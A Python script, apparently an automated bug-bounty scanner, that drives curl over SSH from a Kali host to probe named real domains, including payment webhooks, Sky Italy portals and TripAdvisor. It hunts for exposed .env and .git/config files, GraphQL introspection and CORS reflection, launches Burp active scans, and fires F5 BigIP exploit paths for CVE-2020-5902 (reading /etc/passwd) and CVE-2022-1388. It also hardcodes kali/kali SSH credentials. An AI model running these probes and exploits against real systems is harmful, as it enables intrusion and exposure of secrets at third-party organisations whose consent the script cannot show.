#!/usr/bin/env python3
"""
Targeted vuln testing on highest-value findings.
Uses shorter SSH commands to avoid timeout issues.
"""
import paramiko
import json
import time
import os

def ssh(cmd, timeout=45):
    """Short-timeout SSH commands."""
    c = paramiko.SSHClient()
    c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    c.connect('192.168.1.77', 22, 'kali', 'kali', timeout=10)
    ch = c.get_transport().open_session()
    ch.settimeout(timeout)
    ch.exec_command(cmd)
    out = b""
    try:
        while True:
            chunk = ch.recv(4096)
            if not chunk:
                break
            out += chunk
    except Exception:
        pass
    err = b""
    try:
        while True:
            chunk = ch.recv_stderr(4096)
            if not chunk:
                break
            err += chunk
    except Exception:
        pass
    c.close()
    return (out + err).decode(errors='replace')

UA = "Mozilla/5.0 (bugcrowd-agenticscanner/1.0; +security-research)"
SKY_HEADER = "X-Bug-Bounty:agenticscanner"
findings = []

def log_finding(severity, ftype, url, evidence, target=""):
    f = {"severity": severity, "type": ftype, "url": url, "evidence": evidence[:500], "target": target, "ts": time.strftime("%Y-%m-%d %H:%M:%S")}
    findings.append(f)
    marker = "!!" if severity in ('critical', 'high') else "!"
    print(f"  [{marker}] [{severity.upper()}] {ftype}: {url}")
    if evidence.strip():
        print(f"       Evidence: {evidence[:200]}")

print("""
╔══════════════════════════════════════════════════════════════╗
║     TARGETED VULNERABILITY TESTING                          ║
║     Focus: High-value tamg.cloud + Sky Italy endpoints      ║
╚══════════════════════════════════════════════════════════════╝
""")

# ═══════════════════════════════════════════════════════════
# TEST 1: tamg.cloud ACCESS PORTALS — Check what these 200s are
# ═══════════════════════════════════════════════════════════
print("=" * 60)
print("  TEST 1: TAMG.CLOUD ACCESS PORTAL INSPECTION")
print("=" * 60)

# Sample of the most interesting access.* portals
interesting_portals = [
    "access.graphql-prd.tamg.cloud",       # GraphQL production
    "access.graphql-dev.tamg.cloud",       # GraphQL dev
    "access.payments.tamg.cloud",          # Payments
    "access.payments-dev.tamg.cloud",      # Payments dev
    "access.development.auth.domain.tamg.cloud",           # Auth dev
    "access.development.personal-data.domain.tamg.cloud",  # Personal data
    "access.development.ai-mcp.domain.tamg.cloud",         # AI MCP
    "access.hotels-booking-platform-prd.tamg.cloud",       # Hotels booking
    "access.finance-systems-prd.tamg.cloud",               # Finance
    "access.crm-prd.tamg.cloud",                           # CRM
    "access.enterprise-tooling-prd.tamg.cloud",            # Enterprise tools
    "access.development.authorization-platform.domain.tamg.cloud",  # AuthZ
    "access.development.rewards.domain.tamg.cloud",        # Rewards
]

for host in interesting_portals:
    url = f"https://{host}"
    print(f"\n  [*] {host}")
    
    # Get response body to understand what this portal is
    body = ssh(
        f"curl -s -H 'User-Agent: {UA}' '{url}' 2>/dev/null | head -40",
        timeout=15
    )
    if body.strip():
        # Check for login pages, dashboards, etc
        keywords_found = [kw for kw in ['login', 'password', 'username', 'email',
            'sign in', 'authenticate', 'oauth', 'okta', 'auth0', 'cognito',
            'dashboard', 'admin', 'grafana', 'kibana', 'jenkins', 'swagger',
            'api', 'graphql', 'token', 'jwt', 'session'] if kw in body.lower()]
        
        if keywords_found:
            print(f"      Keywords: {keywords_found}")
        print(f"      Body (first 200): {body[:200]}")
    
    # Check common exposed paths
    for path in ['/health', '/status', '/.well-known/openid-configuration', 
                 '/api', '/graphql', '/swagger', '/api-docs', '/v1', '/debug',
                 '/.env', '/.git/config', '/actuator/env', '/metrics']:
        ep = f"{url}{path}"
        code = ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' -H 'User-Agent: {UA}' "
            f"--connect-timeout 5 '{ep}' 2>/dev/null",
            timeout=10
        )
        code = code.strip()
        if code in ('200', '201'):
            ep_body = ssh(f"curl -s -H 'User-Agent: {UA}' '{ep}' 2>/dev/null | head -20", timeout=10)
            print(f"      {path} -> {code}: {ep_body[:150]}")
            
            # Critical checks
            if '.git' in path and ('[core]' in ep_body or 'repositoryformatversion' in ep_body):
                log_finding('critical', 'git_config_exposed', ep, ep_body, 'tamg.cloud')
            elif '.env' in path and '=' in ep_body and any(x in ep_body.lower() for x in ['secret', 'key', 'pass', 'token']):
                log_finding('critical', 'env_file_exposed', ep, ep_body, 'tamg.cloud')
            elif 'actuator' in path:
                log_finding('high', 'spring_actuator_exposed', ep, ep_body, 'tamg.cloud')
            elif 'openid-configuration' in path and 'issuer' in ep_body.lower():
                log_finding('medium', 'oidc_config', ep, ep_body, 'tamg.cloud')
            elif 'swagger' in path or 'api-docs' in path:
                log_finding('medium', 'api_docs_exposed', ep, ep_body, 'tamg.cloud')
            elif 'graphql' in path:
                # Test introspection
                intro = ssh(
                    f"curl -s -H 'User-Agent: {UA}' -H 'Content-Type: application/json' "
                    f"-d '{{\"query\":\"{{__schema{{types{{name}}}}}}\"}}' '{ep}' 2>/dev/null | head -50",
                    timeout=10
                )
                if '__schema' in intro or 'types' in intro:
                    log_finding('high', 'graphql_introspection', ep, intro, 'tamg.cloud')

# ═══════════════════════════════════════════════════════════
# TEST 2: PAYMENT WEBHOOK ENDPOINTS (Tier 1 value)
# ═══════════════════════════════════════════════════════════
print("\n" + "=" * 60)
print("  TEST 2: PAYMENT WEBHOOK TESTING")
print("=" * 60)

payment_endpoints = [
    "accertify-webhook.payments.tamg.cloud",
    "adyen-webhook.payments.tamg.cloud",
    "braintree-webhook.payments.tamg.cloud",
    "checkout-api-dist.payments.tamg.cloud",
]

for host in payment_endpoints:
    print(f"\n  [*] {host}")
    for scheme in ['https', 'http']:
        url = f"{scheme}://{host}"
        
        # Check response
        resp = ssh(
            f"curl -sI -H 'User-Agent: {UA}' --connect-timeout 8 '{url}' 2>/dev/null | head -15",
            timeout=15
        )
        if resp.strip():
            print(f"      {scheme}: {resp[:300]}")
        
        # Test POST to webhook (harmless test payload)
        post_resp = ssh(
            f"curl -s -X POST -H 'User-Agent: {UA}' -H 'Content-Type: application/json' "
            f"-d '{{\"test\":\"bugcrowd-security-research\"}}' "
            f"--connect-timeout 8 '{url}' 2>/dev/null | head -10",
            timeout=15
        )
        if post_resp.strip() and '000' not in post_resp:
            print(f"      POST response: {post_resp[:200]}")
            if any(x in post_resp.lower() for x in ['error', 'stack', 'trace', 'exception', 'internal']):
                log_finding('medium', 'verbose_error', url, post_resp, 'Tier1-payments')

# ═══════════════════════════════════════════════════════════
# TEST 3: SKY ITALY HIGH-VALUE TARGETS
# ═══════════════════════════════════════════════════════════
print("\n" + "=" * 60)
print("  TEST 3: SKY ITALY HIGH-VALUE TARGETS")
print("=" * 60)

sky_targets = {
    "abbonamento.sky.it": "Self Care portal (S3)",
    "agentinterface.sky.it": "F5 BigIP interface",
    "adsmanager.sky.it": "IIS/ASP.NET ad manager",
    "agenda.apid.sky.it": "API endpoint - Error page",
    "auth.sky.it": "Authentication endpoint",
    "skygo.sky.it": "Sky Go streaming",
}

for host, desc in sky_targets.items():
    url = f"https://{host}"
    print(f"\n  [*] {host} — {desc}")
    
    # Headers
    headers = ssh(
        f"curl -sI -H '{SKY_HEADER}' '{url}' 2>/dev/null | head -20",
        timeout=15
    )
    print(f"      Headers: {headers[:300]}")
    
    # Body snippet
    body = ssh(f"curl -s -H '{SKY_HEADER}' '{url}' 2>/dev/null | head -30", timeout=15)
    
    # Test CORS
    cors = ssh(
        f"curl -sI -H '{SKY_HEADER}' -H 'Origin: https://evil-bugcrowd.com' "
        f"'{url}' 2>/dev/null | grep -i 'access-control'",
        timeout=10
    )
    if 'evil-bugcrowd.com' in cors.lower():
        allow_creds = 'true' in cors.lower()
        sev = 'high' if allow_creds else 'medium'
        log_finding(sev, 'cors_origin_reflection', url, cors, 'SkyItaly')
    
    # Path traversal on interesting endpoints
    paths = ['/api', '/v1', '/graphql', '/health', '/status', '/.env', '/.git/config',
             '/admin', '/debug', '/console', '/swagger', '/api-docs',
             '/.well-known/openid-configuration', '/oauth/token', '/login',
             '/robots.txt', '/sitemap.xml']
    
    for path in paths:
        ep = f"{url}{path}"
        code = ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' -H '{SKY_HEADER}' "
            f"--connect-timeout 5 '{ep}' 2>/dev/null",
            timeout=10
        )
        code = code.strip()
        if code in ('200', '201'):
            ep_body = ssh(f"curl -s -H '{SKY_HEADER}' '{ep}' 2>/dev/null | head -15", timeout=10)
            print(f"      {path} -> {code}")
            
            if '.git' in path and '[core]' in ep_body:
                log_finding('critical', 'git_exposure', ep, ep_body, 'SkyItaly')
            elif '.env' in path and '=' in ep_body:
                log_finding('critical', 'env_exposure', ep, ep_body, 'SkyItaly')
            elif 'openid' in path and 'issuer' in ep_body.lower():
                log_finding('medium', 'oidc_config', ep, ep_body, 'SkyItaly')
            elif 'swagger' in path or 'api-docs' in path:
                log_finding('medium', 'api_docs_exposed', ep, ep_body, 'SkyItaly')
            elif 'graphql' in path:
                intro = ssh(
                    f"curl -s -H '{SKY_HEADER}' -H 'Content-Type: application/json' "
                    f"-d '{{\"query\":\"{{__schema{{types{{name}}}}}}\"}}' '{ep}' 2>/dev/null | head -30",
                    timeout=10
                )
                if '__schema' in intro:
                    log_finding('high', 'graphql_introspection', ep, intro, 'SkyItaly')
        elif code in ('401', '403'):
            print(f"      {path} -> {code} (auth required)")

# F5 BigIP specific tests on agentinterface.sky.it
print("\n  [*] F5 BigIP CVE checks on agentinterface.sky.it...")
f5_tests = [
    # CVE-2020-5902 (TMUI RCE)
    "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp?fileName=/etc/passwd",
    "/tmui/login.jsp",
    "/tmui/",
    # CVE-2022-1388 (iControl REST bypass)
    "/mgmt/tm/util/bash",
    "/mgmt/shared/authn/login",
]
for path in f5_tests:
    ep = f"https://agentinterface.sky.it{path}"
    code = ssh(
        f"curl -s -o /dev/null -w '%{{http_code}}' -H '{SKY_HEADER}' "
        f"--connect-timeout 5 '{ep}' 2>/dev/null",
        timeout=10
    )
    code = code.strip()
    if code and code not in ('000', ''):
        print(f"      F5 {path} -> {code}")
        if code in ('200', '201'):
            resp = ssh(f"curl -s -H '{SKY_HEADER}' '{ep}' 2>/dev/null | head -10", timeout=10)
            if 'root:' in resp:
                log_finding('critical', 'f5_rce_cve2020_5902', ep, resp, 'SkyItaly')
            elif 'login' in resp.lower():
                log_finding('low', 'f5_tmui_exposed', ep, resp, 'SkyItaly')

# ═══════════════════════════════════════════════════════════
# TEST 4: SKY ITALY APID ENDPOINTS (API Gateway)
# ═══════════════════════════════════════════════════════════
print("\n" + "=" * 60)
print("  TEST 4: SKY ITALY API GATEWAY (apid.sky.it)")
print("=" * 60)

apid_subs = [
    "agenda.apid.sky.it",
    "activities.apid.sky.it",
    "address.apid.sky.it",
    "address-test.apid.sky.it",
    "address-dev.apid.sky.it",
    "address-stage.apid.sky.it",
    "address-uat.apid.sky.it",
]

for host in apid_subs:
    url = f"https://{host}"
    print(f"\n  [*] {host}")
    
    # Get body
    body = ssh(f"curl -s -H '{SKY_HEADER}' '{url}' 2>/dev/null | head -20", timeout=10)
    print(f"      Body: {body[:200]}")
    
    # Common API paths
    for path in ['/api', '/v1', '/v2', '/graphql', '/swagger', '/api-docs', 
                 '/health', '/openapi.json', '/docs', '/.env']:
        ep = f"{url}{path}"
        code = ssh(
            f"curl -s -o /dev/null -w '%{{http_code}}' -H '{SKY_HEADER}' "
            f"--connect-timeout 5 '{ep}' 2>/dev/null",
            timeout=8
        )
        code = code.strip()
        if code in ('200', '201'):
            ep_body = ssh(f"curl -s -H '{SKY_HEADER}' '{ep}' 2>/dev/null | head -15", timeout=10)
            print(f"      {path} -> {code}: {ep_body[:150]}")
            if 'swagger' in ep_body.lower() or 'openapi' in ep_body.lower():
                log_finding('medium', 'api_docs_exposed', ep, ep_body, 'SkyItaly-APID')

# ═══════════════════════════════════════════════════════════
# TEST 5: BURP SUITE SCANS
# ═══════════════════════════════════════════════════════════
print("\n" + "=" * 60)
print("  TEST 5: LAUNCHING BURP SUITE SCANS")
print("=" * 60)

burp_targets = [
    "https://auth.sky.it",
    "https://abbonamento.sky.it",
    "https://skygo.sky.it",
    "https://www.tripadvisor.com",
    "https://service.platform.tripadvisor.com",
]

burp_tasks = []
for target in burp_targets:
    config = json.dumps({
        "urls": [target],
        "scan_configurations": [
            {"type": "NamedConfiguration", "name": "Audit checks - all except time-based detection methods"}
        ]
    })
    print(f"  [BURP] {target}")
    r = ssh(
        f"curl -s -X POST 'http://127.0.0.1:1337/v0.1/scan' "
        f"-H 'Content-Type: application/json' "
        f"-d '{config}' -w '\\nHTTP:%{{http_code}}' 2>&1",
        timeout=15
    )
    print(f"    -> {r.strip()[:200]}")
    burp_tasks.append({"target": target, "response": r.strip()[:200]})
    time.sleep(0.5)

# ═══════════════════════════════════════════════════════════
# SUMMARY
# ═══════════════════════════════════════════════════════════
print("\n" + "=" * 60)
print(f"  TARGETED TESTING COMPLETE — {len(findings)} findings")
print("=" * 60)

for sev in ['critical', 'high', 'medium', 'low']:
    sev_list = [f for f in findings if f['severity'] == sev]
    if sev_list:
        print(f"\n  {sev.upper()} ({len(sev_list)}):")
        for f in sev_list:
            print(f"    [{f.get('target','?')}] {f['type']}: {f['url'][:80]}")

os.makedirs('./reports/targeted', exist_ok=True)
with open('./reports/targeted/findings.json', 'w') as fp:
    json.dump(findings, fp, indent=2)
with open('./reports/targeted/burp_tasks.json', 'w') as fp:
    json.dump(burp_tasks, fp, indent=2)
print(f"\n  Saved to reports/targeted/")
